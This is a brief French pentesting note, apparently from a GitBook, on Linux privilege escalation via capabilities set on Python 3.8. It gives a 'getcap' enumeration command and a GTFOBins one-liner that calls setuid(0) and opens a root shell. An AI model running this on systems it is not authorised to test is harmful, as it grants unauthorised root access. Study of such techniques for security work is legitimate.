---
icon: user-lock
---

# Capacités (Python3.8) - Élévation de privilèges Linux

### Vulnérabilité Capacités Python3.8

#### Filtrage des **capacités** :

Si nous filtrons par les capacités, Python 3.8 apparaît :

```bash
getcap -r / 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (890).png" alt="" width="554"><figcaption></figcaption></figure>

Nous utilisons le site web [gtfobins](https://gtfobins.github.io/#+capabilities) pour obtenir de l'aide.

```bash
python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

<figure><img src="../../../.gitbook/assets/image (891).png" alt=""><figcaption></figcaption></figure>
